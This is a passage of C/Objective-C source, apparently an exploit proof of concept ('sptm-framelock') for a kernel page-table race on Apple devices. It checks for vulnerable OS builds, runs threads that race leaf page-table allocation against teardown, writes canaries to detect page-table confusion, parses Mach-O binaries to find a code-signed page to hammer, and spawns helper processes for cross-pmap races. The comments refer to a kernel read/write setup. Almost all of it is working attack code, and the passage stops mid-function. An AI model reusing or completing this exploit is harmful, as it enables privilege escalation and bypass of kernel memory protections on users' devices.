static _Atomic int gFL_FsPwriteOkId = 0;
static _Atomic unsigned long long gFL_FsPwriteDoneNs = 0;
static _Atomic unsigned long gFL_FsStalePre = 0;
static _Atomic unsigned long gFL_FsStaleMid = 0;
static _Atomic unsigned long gFL_FsEarlyPost = 0;
static _Atomic int gFL_FsMidLogged = 0;
static _Atomic long long gFL_FsOkDeltaMax = -0x7fffffffffffffffLL;
static _Atomic long long gFL_FsFailDeltaMin = 0x7fffffffffffffffLL;
static _Atomic unsigned long gFL_FsOkLate = 0;
static _Atomic long long gFL_FsPrimeOkMaxNs = -1;
static _Atomic long long gFL_FsPrimeFailMinNs = 0x7fffffffffffffffLL;
#define FL_FS_BUCKETS 12
static _Atomic unsigned long gFL_FsBOk[FL_FS_BUCKETS];
static _Atomic unsigned long gFL_FsBFail[FL_FS_BUCKETS];
static _Atomic unsigned long gFL_FsBStale[FL_FS_BUCKETS];
static _Atomic long long gFL_FsDelayNs = 0;
static _Atomic unsigned long gFL_FsIters = 0;
static _Atomic unsigned long gFL_FsPwriteOk = 0;
static _Atomic unsigned long gFL_FsFaultOk = 0;
static _Atomic unsigned long gFL_FsFaultSigbus = 0;
static _Atomic unsigned long gFL_FsPrimeOk = 0;
static _Atomic unsigned long gFL_FsPrimeFail = 0;
static _Atomic unsigned long gFL_FsStaleCand = 0;
static _Atomic int gFL_FsLogCount = 0;
static _Atomic int gFL_FsErrLogged = 0;
#define FL_SWEEP_BUCKETS 21
static _Atomic unsigned long gFL_SweepBRefault[FL_SWEEP_BUCKETS];
static _Atomic unsigned long gFL_SweepBSigbus[FL_SWEEP_BUCKETS];
static _Atomic unsigned long gFL_SweepBPrimeOk[FL_SWEEP_BUCKETS];
static _Atomic unsigned long gFL_SweepBPrimeFail[FL_SWEEP_BUCKETS];
static _Atomic unsigned long gFL_SweepBStale[FL_SWEEP_BUCKETS];

// v1.11 stale-GMMU / explicit detachBacking reclaim telemetry
#define FL_STALE_MAGIC 0xA1B2C3D4u
#define FL_STALE_REC_BASE 0x52454300u
#define FL_STALE_REC_MASK 0xFFFFFF00u
#define FL_STALE_DATA_MARKER 0x50414745u
#define FL_STALE_NEW_MARKER 0x4E455731u
static _Atomic uint64_t gFL_StaleVA = 0;
static _Atomic uint64_t gFL_StaleDetachNs = 0;
static _Atomic uint64_t gFL_StaleCycle = 0;
static _Atomic uint32_t gFL_StaleMagic = FL_STALE_MAGIC;
static _Atomic unsigned long gFL_StaleCycles = 0;
static _Atomic unsigned long gFL_StaleDetachAttempts = 0;
static _Atomic unsigned long gFL_StaleDetachOK = 0;
static _Atomic unsigned long gFL_StaleDetachErr = 0;
static _Atomic int gFL_StaleDetachUnsupportedLogged = 0;
static _Atomic unsigned long gFL_StaleRawProbes = 0;
static _Atomic unsigned long gFL_StaleRawMagic = 0;
static _Atomic unsigned long gFL_StaleRawZero = 0;
static _Atomic unsigned long gFL_StaleRawMarker = 0;
static _Atomic unsigned long gFL_StaleRawData = 0;
static _Atomic unsigned long gFL_StaleRawPte = 0;
static _Atomic unsigned long gFL_StaleRawOther = 0;
static _Atomic unsigned long gFL_StaleRawMixed = 0;
static _Atomic unsigned long gFL_StaleRawNew = 0;
static _Atomic unsigned long gFL_StaleProbeErr = 0;
static _Atomic int gFL_StaleProbeErrLogged = 0;
static _Atomic unsigned long gFL_StaleMarkerAllocs = 0;
static _Atomic unsigned long gFL_StaleTwigAllocs = 0;
static _Atomic unsigned long gFL_StaleVictimDeallocs = 0;
static _Atomic unsigned long gFL_StaleNewDeallocs = 0;
static _Atomic unsigned long gFL_StaleReplaceAttempts = 0;
static _Atomic unsigned long gFL_StaleReplaceOK = 0;
static _Atomic unsigned long gFL_StaleReplaceFail = 0;
static _Atomic unsigned long gFL_StaleOldDeallocAtReplace = 0;
static _Atomic unsigned long gFL_StaleOldDeallocPhase1 = 0;
static _Atomic unsigned long gFL_StaleOldDeallocAtRelease = 0;
static _Atomic int gFL_StaleReplaceUnsupportedLogged = 0;
static _Atomic uint64_t gFL_StaleFirstMarkerUs = UINT64_MAX;
static _Atomic uint64_t gFL_StaleFirstDataUs = UINT64_MAX;
static _Atomic uint64_t gFL_StaleFirstPteUs = UINT64_MAX;
static _Atomic uint64_t gFL_StaleFirstZeroUs = UINT64_MAX;
static _Atomic uint64_t gFL_StaleFirstOtherUs = UINT64_MAX;
static _Atomic int gFL_V40DiagMode = 0;
static _Atomic uint64_t gFL_StaleVA2 = 0;
static _Atomic unsigned long gFL_StaleVA2Probes = 0;
static _Atomic unsigned long gFL_StaleVA2New = 0;
static _Atomic unsigned long gFL_StaleVA2Other = 0;
static _Atomic int gFL_StaleVA2Logs = 0;
static _Atomic uint64_t gFL_StaleSpan = 0;
static _Atomic uint64_t gFL_StalePageSize = 0;
static _Atomic unsigned long gFL_StaleProbeIdx = 0;
static _Atomic unsigned long gFL_StaleProbePageLogs = 0;
static char gFL_SafeExecPath[PATH_MAX];
static _Atomic int gFL_SafeExecValid = 0;

// v1.11 strategy/phase breakdown
#define FL_V38_STRATS 4
#define FL_V38_PHASES 3
static _Atomic int gFL_StaleStrategy = 0;
static _Atomic int gFL_StalePhase = 0;
static _Atomic unsigned long gFL_S38Raw[FL_V38_STRATS];
static _Atomic unsigned long gFL_S38Magic[FL_V38_STRATS];
static _Atomic unsigned long gFL_S38Zero[FL_V38_STRATS];
static _Atomic unsigned long gFL_S38Rec[FL_V38_STRATS];
static _Atomic unsigned long gFL_S38Data[FL_V38_STRATS];
static _Atomic unsigned long gFL_S38Pte[FL_V38_STRATS];
static _Atomic unsigned long gFL_S38Other[FL_V38_STRATS];
static _Atomic unsigned long gFL_S38New[FL_V38_STRATS];
static _Atomic unsigned long gFL_P38Raw[FL_V38_PHASES];
static _Atomic unsigned long gFL_P38Magic[FL_V38_PHASES];
static _Atomic unsigned long gFL_P38Zero[FL_V38_PHASES];
static _Atomic unsigned long gFL_P38Rec[FL_V38_PHASES];
static _Atomic unsigned long gFL_P38Data[FL_V38_PHASES];
static _Atomic unsigned long gFL_P38Pte[FL_V38_PHASES];
static _Atomic unsigned long gFL_P38Other[FL_V38_PHASES];
static _Atomic unsigned long gFL_P38New[FL_V38_PHASES];
static _Atomic int gFL_S38MadvErrLogged[FL_V38_STRATS];

struct fl_helper_shared {
    _Atomic int start;
    _Atomic int stop;
    _Atomic int ready;
    long long file_off;
    unsigned long page_size;
    char exe_path[PATH_MAX];
    _Atomic unsigned long iters[4];
};
static struct fl_helper_shared *gFL_HelperShared = NULL;
static pid_t gFL_HelperPids[4] = { -1, -1, -1, -1 };
static int gFL_NHelpers = 0;
static char gFL_HelperPath[PATH_MAX];

static void fl_log(const char *fmt, ...)
{
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (gFL_Logger) gFL_Logger(buf);
    else fprintf(stderr, "[sptm-framelock] %s\n", buf);
}

static void fl_sleep_ms(unsigned ms)
{
    usleep(ms * 1000u);
}

static uint64_t fl_now_ns(void)
{
    struct timespec ts;
    if (clock_gettime(CLOCK_MONOTONIC, &ts) != 0) return 0;
    return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}

static void fl_bump(int worker)
{
    atomic_fetch_add_explicit(&gFL_Iters[worker], 1, memory_order_relaxed);
}

static inline void fl_barrier(void)
{
#if defined(__aarch64__)
    __asm__ volatile("dsb ish" ::: "memory");
#else
    atomic_thread_fence(memory_order_seq_cst);
#endif
}

static inline void fl_cpu_relax(void)
{
#if defined(__aarch64__)
    __asm__ volatile("yield" ::: "memory");
#else
    atomic_thread_fence(memory_order_relaxed);
#endif
}

struct fl_barrier {
    _Atomic unsigned count;
    _Atomic unsigned generation;
    unsigned participants;
};

static void fl_barrier_init(struct fl_barrier *b, unsigned participants)
{
    atomic_store_explicit(&b->count, 0, memory_order_relaxed);
    atomic_store_explicit(&b->generation, 0, memory_order_relaxed);
    b->participants = participants;
}

// Stop-aware sense-reversing barrier. Returns immediately once gFL_Stop is set
// so a shutting-down worker cannot deadlock its partner.
static void fl_barrier_wait(struct fl_barrier *b)
{
    if (!b) return;
    if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) return;
    unsigned gen = atomic_load_explicit(&b->generation, memory_order_acquire);
    unsigned arrived =
        atomic_fetch_add_explicit(&b->count, 1, memory_order_acq_rel) + 1;
    if (arrived == b->participants) {
        atomic_store_explicit(&b->count, 0, memory_order_relaxed);
        atomic_fetch_add_explicit(&b->generation, 1, memory_order_release);
        return;
    }
    while (atomic_load_explicit(&b->generation, memory_order_acquire) == gen) {
        if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) return;
        fl_cpu_relax();
    }
}

static BOOL fl_version_is_vulnerable(NSString **outBuild)
{
    char build[64] = {0};
    size_t len = sizeof(build);
    if (sysctlbyname("kern.osversion", build, &len, NULL, 0) != 0) {
        if (outBuild) *outBuild = @"?";
        return NO;
    }
    NSString *b = [NSString stringWithUTF8String:build];
    if (outBuild) *outBuild = b;
    // Fixed in 27.4 beta (24D). Vulnerable across 27.0-27.3.x.
    if ([b hasPrefix:@"24D"]) return NO;
    return [b hasPrefix:@"24A"] || [b hasPrefix:@"24B"] || [b hasPrefix:@"24C"];
}

// ---------------------------------------------------------------------------
// Worker 1: shared file-backed aliases + W^X/map-protect style churn
// ---------------------------------------------------------------------------

struct alias_ctx {
    int fd;
    unsigned bytes;
    unsigned seed;
};

static void *alias_worker(void *arg)
{
    struct alias_ctx *ctx = (struct alias_ctx *)arg;
    if (ctx->fd < 0) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_sleep_ms(1);
        }
        return NULL;
    }
    unsigned long i = 0;

    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        uint8_t *a = mmap(NULL, ctx->bytes, PROT_READ | PROT_WRITE,
                          MAP_SHARED, ctx->fd, 0);
        if (a == MAP_FAILED) { fl_sleep_ms(1); continue; }

        uint8_t *b = mmap(NULL, ctx->bytes, PROT_READ | PROT_WRITE,
                          MAP_SHARED, ctx->fd, 0);
        if (b != MAP_FAILED) {
            uint8_t *rb = mmap(NULL, ctx->bytes, PROT_READ, MAP_SHARED,
                               ctx->fd, 0);
            volatile uint8_t *sink = NULL;
            if (rb != MAP_FAILED) sink = (volatile uint8_t *)rb;

            uint8_t pattern = (uint8_t)(0x41u + (i & 0x3Fu));
            size_t off = (i * 37u) % ctx->bytes;
            memset(b, pattern, ctx->bytes);
            fl_barrier();
            uint8_t self = ((volatile uint8_t *)b)[off];
            if (mprotect(a, ctx->bytes, PROT_READ) != 0) { /* ignore */ }
            if (sink && self == pattern) {
                fl_barrier();
                uint8_t got = sink[off];
                if (got != pattern && i > 1) {
                    fl_barrier();
                    uint8_t g2 = sink[off];
                    if (g2 == got && got != pattern) {
                        atomic_fetch_add_explicit(&gFL_Anomalies, 1,
                                                  memory_order_relaxed);
                        fl_log("alias pattern mismatch 0x%02x != 0x%02x at iter %lu",
                               got, pattern, i);
                    }
                }
            }

            (void)mprotect(a, ctx->bytes, PROT_READ | PROT_WRITE);
            (void)mprotect(a, ctx->bytes, PROT_READ | PROT_EXEC);
            (void)mprotect(a, ctx->bytes, PROT_NONE);
            (void)mprotect(a, ctx->bytes, PROT_READ | PROT_WRITE);

            if (rb != MAP_FAILED) munmap(rb, ctx->bytes);
            munmap(b, ctx->bytes);
        }

        munmap(a, ctx->bytes);
        fl_bump(0);
        i++;
    }
    return NULL;
}

// ---------------------------------------------------------------------------
// Worker 2: paired leaf page-table twig churn
//
// Two threads share one 32 MiB-aligned leaf-table twig and operate on
// different pages inside it. Each cycle faults both pages into the empty
// twig concurrently (racing pmap_expand/sptm_map_table + page-table retype),
// then replaces both mappings with PROT_NONE so the leaf table becomes empty
// and is freed (sptm_unmap_table + PAGE_TABLE -> DEFAULT). The next cycle
// reallocates the twig. MAP_FIXED replacement keeps the reserved VA range
// populated at all times, so no other mmap(NULL) can land inside it.
// ---------------------------------------------------------------------------

struct twig_ctx {
    size_t offset;
    unsigned seed;
    struct fl_barrier *barrier;
};

static void *twig_worker(void *arg)
{
    struct twig_ctx *ctx = (struct twig_ctx *)arg;
    const size_t pg = gPageSize;
    uint8_t *slot = gPTBase + ctx->offset;
    unsigned long i = 0;

    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        fl_barrier_wait(ctx->barrier);

        if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) break;

        uint8_t *p = mmap(slot, pg, PROT_READ | PROT_WRITE,
                          MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        if (p != MAP_FAILED) {
            p[0] = (uint8_t)(i + ctx->seed);
            p[pg - 1] = (uint8_t)(i ^ ctx->seed);
            (void)mprotect(p, pg, PROT_READ);
        }

        fl_barrier_wait(ctx->barrier);

        // Replace with a PROT_NONE VMA. This drops the mapping/PTE without
        // leaving a hole in the reserved arena. When both pages in the twig
        // are gone the leaf page table is freed/retyped.
        (void)mmap(slot, pg, PROT_NONE,
                   MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);

        fl_bump(1);
        i++;
    }
    return NULL;
}

// Unsynchronized leaf-twig race workers: two threads share one 32 MiB leaf
// table but map/fault and tear down their pages independently, so a leaf-table
// allocation / sptm_map_table on one CPU can overlap leaf-table deletion /
// sptm_unmap_table / PAGE_TABLE->DEFAULT retype on another CPU.
struct twig_race_ctx {
    size_t offset;
    unsigned seed;
    unsigned long delay_us;
};

static void *twig_race_worker(void *arg)
{
    struct twig_race_ctx *ctx = (struct twig_race_ctx *)arg;
    const size_t pg = gPageSize;
    uint8_t *slot = gPTBase + ctx->offset;
    unsigned long i = 0;
    if (ctx->delay_us) usleep((useconds_t)ctx->delay_us);
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        uint8_t *p = mmap(slot, pg, PROT_READ | PROT_WRITE,
                          MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        if (p != MAP_FAILED) {
            p[0] = (uint8_t)(i + ctx->seed);
            p[pg - 1] = (uint8_t)(i ^ ctx->seed);
            __asm__ volatile("" ::: "memory");
        }
        // Small per-worker stagger/jitter to keep map and teardown phases of
        // the paired workers overlapping without holding a common barrier.
        if (((i + ctx->seed) & 3u) == 0u) sched_yield();
        (void)mmap(slot, pg, PROT_NONE,
                   MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        fl_bump(1);
        i++;
    }
    return NULL;
}

// Phase-aligned leaf-table teardown-vs-fault workers.
// Role 0 (fault): own a RW VMA that is not yet faulted.
// Role 1 (teardown): touch its page first so the shared leaf table exists,
// then on the race phase remove its PTE while role 0 faults into the same
// leaf table. This targets the window where pmap_remove() sees the leaf table
// empty and tears it down / retypes it while another CPU is entering it via
// sptm_map_page()/frame_acquire().
struct twig_pair_ctx {
    size_t offset_fault;
    size_t offset_remove;
    unsigned seed;
    int role;
    struct fl_barrier *barrier;
};

static void *twig_pair_worker(void *arg)
{
    struct twig_pair_ctx *ctx = (struct twig_pair_ctx *)arg;
    const size_t pg = gPageSize;
    uint8_t *pf = gPTBase + ctx->offset_fault;
    uint8_t *pr = gPTBase + ctx->offset_remove;
    unsigned long i = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        if (ctx->role == 0) {
            // Prepare the fault-target VMA without populating its PTE.
            (void)mmap(pf, pg, PROT_READ | PROT_WRITE,
                       MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            fl_barrier_wait(ctx->barrier);

            // Race phase: fault into the leaf table.
            volatile uint8_t v = pf[0];
            (void)v;
            __asm__ volatile("" ::: "memory");
            fl_barrier_wait(ctx->barrier);

            // Cleanup: drop the PTE so the next cycle starts from an empty
            // leaf table.
            (void)mmap(pf, pg, PROT_NONE,
                       MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            fl_barrier_wait(ctx->barrier);
        } else {
            // Ensure the shared leaf table exists with exactly one PTE.
            uint8_t *p = mmap(pr, pg, PROT_READ | PROT_WRITE,
                              MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            if (p != MAP_FAILED) {
                p[0] = (uint8_t)(i + ctx->seed);
                p[pg - 1] = (uint8_t)(i ^ ctx->seed);
            }
            fl_barrier_wait(ctx->barrier);

            // Sweep a small delay so the teardown lands during the other
            // CPU's fault/pmap_enter window.
            usleep((useconds_t)(i % 16u));
            (void)mmap(pr, pg, PROT_NONE,
                       MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            fl_barrier_wait(ctx->barrier);
            fl_barrier_wait(ctx->barrier);
        }
        fl_bump(1);
        i++;
    }
    return NULL;
}

// ---------------------------------------------------------------------------
// v60: leaf page-table canary race (MAP_TABLE / UNMAP_TABLE)
//
// A pair of threads shares one 32 MiB leaf-table twig.  Role 1 faults a page
// to create the leaf table, then tears it down (PROT_NONE) while role 0 faults
// a separate page in the same twig.  If the leaf-table deletion/free/retype
// races the concurrent pmap_enter/MAP_TABLE, the stale-table frame/type can
// corrupt the freshly installed mapping.  Role 0 writes canary words into its
// faulted page and verifies them after the race; a signal or mismatch is an
// in-band page-table-confusion oracle (no KRW needed).
// ---------------------------------------------------------------------------

static void fl_canary_wait_ns(long long ns)
{
    if (ns <= 0) return;
    struct timespec t0, t1;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    do {
        clock_gettime(CLOCK_MONOTONIC, &t1);
    } while (((long long)(t1.tv_sec - t0.tv_sec) * 1000000000LL +
              (long long)(t1.tv_nsec - t0.tv_nsec)) < ns);
}

static bool fl_canary_safe_read64(volatile uint64_t *p, uint64_t *out)
{
    sigjmp_buf jb;
    if (sigsetjmp(jb, 1) == 0) {
        fl_set_debug_jmp(&jb);
        __asm__ volatile("" ::: "memory");
        *out = *p;
        fl_set_debug_jmp(NULL);
        return true;
    }
    atomic_fetch_add_explicit(&gFL_CanaryFaultHits, 1, memory_order_relaxed);
    return false;
}

static bool fl_canary_safe_write64(volatile uint64_t *p, uint64_t v)
{
    sigjmp_buf jb;
    if (sigsetjmp(jb, 1) == 0) {
        fl_set_debug_jmp(&jb);
        __asm__ volatile("" ::: "memory");
        *p = v;
        fl_set_debug_jmp(NULL);
        return true;
    }
    atomic_fetch_add_explicit(&gFL_CanaryFaultHits, 1, memory_order_relaxed);
    return false;
}

struct canary_ctx {
    size_t twig_off;
    unsigned seed;
    int role;
    struct fl_barrier *barrier;
};

static void *canary_pair_worker(void *arg)
{
    struct canary_ctx *ctx = (struct canary_ctx *)arg;
    const size_t pg = gPageSize;
    uint8_t *p = gPTBase + ctx->twig_off + (ctx->role ? pg : 0);
    unsigned long i = 0;
    int bad_logged = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        uint8_t *q = mmap(p, pg, PROT_READ | PROT_WRITE,
                          MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        if (q != MAP_FAILED) {
            // Swept delay before faulting into the shared leaf table.
            fl_canary_wait_ns((long long)(((i * 97u) +
                                           (unsigned)ctx->role * 31u) %
                                          4000u));
            volatile uint8_t v = q[0];
            (void)v;

            // Canary words in the first 8 PTE slots (offsets 0..56).  If this
            // mapping is backed by a leaf page-table frame, these writes smash
            // its first 8 entries immediately.
            volatile uint64_t *w = (volatile uint64_t *)q;
            uint64_t expected[8];
            for (int k = 0; k < 8; k++) {
                expected[k] = 0xCAFE000000000000ULL |
                              ((uint64_t)(ctx->seed & 0xffu) << 40) |
                              ((uint64_t)(i & 0xffffu) << 16) |
                              (uint64_t)k;
                (void)fl_canary_safe_write64(&w[k], expected[k]);
            }

            // Short window for a concurrent teardown to free/retype the leaf
            // table while this thread's mapping is live.
            fl_canary_wait_ns((long long)((i * 53u) % 1500u));

            bool ok = true;
            for (int k = 0; k < 8; k++) {
                uint64_t got = 0;
                if (!fl_canary_safe_read64(&w[k], &got)) {
                    ok = false;
                    break;
                }
                if (got != expected[k]) {
                    ok = false;
                    if (!bad_logged) {
                        bad_logged = 1;
                        fl_log("v1.11 canary MISMATCH seed=%u role=%d iter=%lu "
                               "off=0x%x exp=0x%llx got=0x%llx",
                               ctx->seed, ctx->role, i, (unsigned)(k * 8),
                               (unsigned long long)expected[k],
                               (unsigned long long)got);
                    }
                    break;
                }
            }
            if (!ok) {
                atomic_fetch_add_explicit(&gFL_CanaryBad, 1,
                                          memory_order_relaxed);
                atomic_fetch_add_explicit(&gFL_Anomalies, 1,
                                          memory_order_relaxed);
            }
            atomic_fetch_add_explicit(&gFL_CanaryIters, 1,
                                      memory_order_relaxed);

            // Drop the PTE; the leaf table may become empty and be freed while
            // the other thread in this twig faults into it.
            (void)mmap(p, pg, PROT_NONE,
                       MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        } else {
            atomic_fetch_add_explicit(&gFL_CanaryFaultHits, 1,
                                      memory_order_relaxed);
        }
        fl_bump(1);
        i++;
    }
    return NULL;
}

// ---------------------------------------------------------------------------
// Worker 3: code-signed file page RX <-> writable-private retype
// ---------------------------------------------------------------------------

static off_t fl_find_signed_page_offset(const char *path)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;

    const off_t pg = (off_t)getpagesize();
    struct stat st;
    if (fstat(fd, &st) != 0 || st.st_size < pg) {
        close(fd);
        return -1;
    }

    off_t slice_off = 0;
    uint32_t magic = 0;
    if (pread(fd, &magic, sizeof(magic), 0) != (ssize_t)sizeof(magic)) {
        close(fd);
        return -1;
    }
    if (magic == FAT_MAGIC || magic == FAT_CIGAM) {
        struct fat_header fh;
        if (pread(fd, &fh, sizeof(fh), 0) != (ssize_t)sizeof(fh)) {
            close(fd);
            return -1;
        }
        uint32_t n = ntohl(fh.nfat_arch);
        if (n > 64) n = 64;
        for (uint32_t i = 0; i < n; i++) {
            struct fat_arch fa;
            off_t pos = (off_t)sizeof(fh) + (off_t)i * (off_t)sizeof(fa);
            if (pread(fd, &fa, sizeof(fa), pos) != (ssize_t)sizeof(fa))
                break;
            int32_t cpu = (int32_t)ntohl((uint32_t)fa.cputype);
            if (cpu == CPU_TYPE_ARM64) {
                slice_off = (off_t)ntohl((uint32_t)fa.offset);
                break;
            }
        }
        if (slice_off <= 0) {
            close(fd);
            return -1;
        }
    }

    struct mach_header_64 mh;
    if (pread(fd, &mh, sizeof(mh), slice_off) != (ssize_t)sizeof(mh) ||
        mh.magic != MH_MAGIC_64) {
        close(fd);
        return -1;
    }

    uint32_t lc_size = mh.sizeofcmds;
    if (lc_size == 0 || lc_size > (4u * 1024u * 1024u)) {
        close(fd);
        return -1;
    }
    uint8_t *lc_buf = (uint8_t *)malloc(lc_size);
    if (!lc_buf) {
        close(fd);
        return -1;
    }
    if (pread(fd, lc_buf, lc_size,
              slice_off + (off_t)sizeof(mh)) != (ssize_t)lc_size) {
        free(lc_buf);
        close(fd);
        return -1;
    }

    uint64_t text_fileoff = 0, text_filesize = 0;
    BOOL have_text = NO;
    BOOL have_cstring = NO;
    off_t cstring_off = -1;

    uint32_t cursor = 0;
    while (cursor + sizeof(struct load_command) <= lc_size) {
        struct load_command *lc =
            (struct load_command *)(lc_buf + cursor);
        if (lc->cmdsize < sizeof(struct load_command) ||
            cursor + lc->cmdsize > lc_size) break;
        if (lc->cmd == LC_SEGMENT_64 &&
            lc->cmdsize >= sizeof(struct segment_command_64)) {
            struct segment_command_64 *seg =
                (struct segment_command_64 *)lc;
            if (strncmp(seg->segname, "__TEXT", 16) == 0) {
                text_fileoff = seg->fileoff;
                text_filesize = seg->filesize;
                have_text = YES;
            }
            uint32_t sect_count = seg->nsects;
            uint32_t need = (uint32_t)sizeof(struct segment_command_64);
            if (sect_count <= (lc->cmdsize - need) /
                                  sizeof(struct section_64)) {
                struct section_64 *sects =
                    (struct section_64 *)((uint8_t *)seg + need);
                for (uint32_t j = 0; j < sect_count; j++) {
                    if (strncmp(sects[j].segname, "__TEXT", 16) == 0 &&
                        strncmp(sects[j].sectname, "__cstring", 16) == 0) {
                        cstring_off = (off_t)sects[j].offset;
                        have_cstring = YES;
                    }
                }
            }
        }
        cursor += lc->cmdsize;
    }
    free(lc_buf);

    if (!have_text || text_filesize < (uint64_t)pg) {
        close(fd);
        return -1;
    }

    off_t chosen = -1;
    if (have_cstring && cstring_off > 0) {
        off_t aligned = (cstring_off / pg) * pg;
        // Do not use file page 0 (Mach-O header) if another page exists.
        if (aligned >= (off_t)text_fileoff &&
            aligned + pg <= (off_t)st.st_size &&
            (uint64_t)aligned + (uint64_t)pg <=
                text_fileoff + text_filesize &&
            text_filesize >= (uint64_t)(2 * pg)) {
            chosen = aligned;
        }
    }
    if (chosen < 0 && text_filesize >= (uint64_t)(2 * pg)) {
        // Fallback: last page of __TEXT, away from the entry/header pages.
        uint64_t last = text_fileoff + text_filesize - (uint64_t)pg;
        uint64_t aligned = last & ~((uint64_t)pg - 1);
        if (aligned + (uint64_t)pg <= (uint64_t)st.st_size)
            chosen = (off_t)aligned;
    }
    close(fd);
    return chosen;
}

// ---------------------------------------------------------------------------
// Cross-pmap helper processes (forked before Terminus init)
//
// Forking before krw_init avoids inheriting the active Terminus socket
// carrier descriptors. Each child uses only raw syscalls (no ObjC/ARC) and
// runs in its own pmap, so file-page frame retypes and leaf-table alloc/free
// occur concurrently with the parent on the same physical frames without
// sharing the parent's pmap lock.
// ---------------------------------------------------------------------------

static void __attribute__((noreturn)) fl_helper_child_main(int child_index)
{
    struct fl_helper_shared *sh = gFL_HelperShared;
    const size_t pg = (size_t)sh->page_size;
    const off_t off = (off_t)sh->file_off;
    int fd = open(sh->exe_path, O_RDONLY);

    uint8_t *twigArena = NULL;
    size_t twig = 2048u * pg;
    if ((child_index & 1) != 0 && twig > 0) {
        void *raw = mmap(NULL, twig * 2u, PROT_NONE,
                         MAP_PRIVATE | MAP_ANON, -1, 0);
        if (raw != MAP_FAILED) {
            uintptr_t aligned = ((uintptr_t)raw + twig - 1u) &
                                ~(uintptr_t)(twig - 1u);
            twigArena = (uint8_t *)aligned;
        }
    }

    while (!atomic_load_explicit(&sh->start, memory_order_acquire)) {
        if (atomic_load_explicit(&sh->stop, memory_order_relaxed)) _exit(0);
        usleep(200);
    }

    unsigned long i = 0;
    while (!atomic_load_explicit(&sh->stop, memory_order_relaxed)) {
        if ((child_index & 1) == 0) {
            // Cross-pmap signed __TEXT frame retype hammer.
            if (fd >= 0) {
                uint8_t *rx = mmap(NULL, pg, PROT_READ | PROT_EXEC,
                                   MAP_PRIVATE, fd, off);
                uint8_t *rw = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                                   MAP_PRIVATE, fd, off);
                if (rx != MAP_FAILED) {
                    volatile uint8_t v = rx[0];
                    (void)v;
                }
                if (rw != MAP_FAILED) {
                    volatile uint8_t v = rw[pg / 2u];
                    (void)v;
                }
                if (rw != MAP_FAILED) munmap(rw, pg);
                if (rx != MAP_FAILED) munmap(rx, pg);
            } else {
                usleep(1000);
            }
        } else if (twigArena) {
            // Cross-pmap leaf page-table twig allocate/free churn.
            uint8_t *p = mmap(twigArena, pg, PROT_READ | PROT_WRITE,
                              MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            if (p != MAP_FAILED) {
                p[0] = (uint8_t)i;
                p[pg - 1u] = (uint8_t)(i >> 8);
            }
            (void)mmap(twigArena, pg, PROT_NONE,
                       MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        } else {
            usleep(1000);
        }
        i++;
        atomic_fetch_add_explicit(&sh->iters[child_index], 1,
                                  memory_order_relaxed);
    }

    if (fd >= 0) close(fd);
    _exit(0);
}

int sptm_framelock_poc_prepare_helpers(void)
{
    if (gFL_NHelpers > 0) return 0;
    gPageSize = (size_t)getpagesize();
    if (gPageSize == 0) gPageSize = 0x4000;

    NSString *exe = [NSBundle mainBundle].executablePath;
    if (!exe.length) {
        char pathBuf[PATH_MAX] = {0};
        uint32_t size = (uint32_t)sizeof(pathBuf);
        if (_NSGetExecutablePath(pathBuf, &size) == 0)
            exe = [NSString stringWithUTF8String:pathBuf];
    }
    if (!exe.length) { errno = ENOENT; return -20; }
    off_t off = fl_find_signed_page_offset(exe.fileSystemRepresentation);
    if (off < 0) { errno = ENOENT; return -21; }

    NSString *tmpPath = [NSTemporaryDirectory()
        stringByAppendingPathComponent:@"sptm-helper-XXXXXX"];
    char *tmpl = strdup(tmpPath.fileSystemRepresentation);
    int shmfd = tmpl ? mkstemp(tmpl) : -1;
    if (tmpl && shmfd >= 0)
        strlcpy(gFL_HelperPath, tmpl, sizeof(gFL_HelperPath));
    free(tmpl);
    if (shmfd < 0) { int e = errno; errno = e; return -22; }
    if (ftruncate(shmfd, (off_t)sizeof(struct fl_helper_shared)) != 0) {
        int e = errno;
        close(shmfd);
        errno = e;
        return -23;
    }
    void *mem = mmap(NULL, sizeof(struct fl_helper_shared),
                     PROT_READ | PROT_WRITE, MAP_SHARED, shmfd, 0);
    close(shmfd);
    if (mem == MAP_FAILED) { int e = errno; errno = e; return -24; }
    struct fl_helper_shared *sh = (struct fl_helper_shared *)mem;
    memset(sh, 0, sizeof(*sh));
    sh->file_off = (long long)off;
    sh->page_size = (unsigned long)gPageSize;
    strlcpy(sh->exe_path, exe.fileSystemRepresentation, sizeof(sh->exe_path));
    gFL_HelperShared = sh;

    const char *self_path = exe.fileSystemRepresentation;
    for (int idx = 0; idx < 4; idx++) {
        char idxbuf[16];
        snprintf(idxbuf, sizeof(idxbuf), "%d", idx);
        char *argv[5] = {
            (char *)self_path, (char *)"--sptm-helper",
            gFL_HelperPath, idxbuf, NULL
        };
        pid_t pid = -1;
        int rc = posix_spawn(&pid, self_path, NULL, NULL, argv, environ);
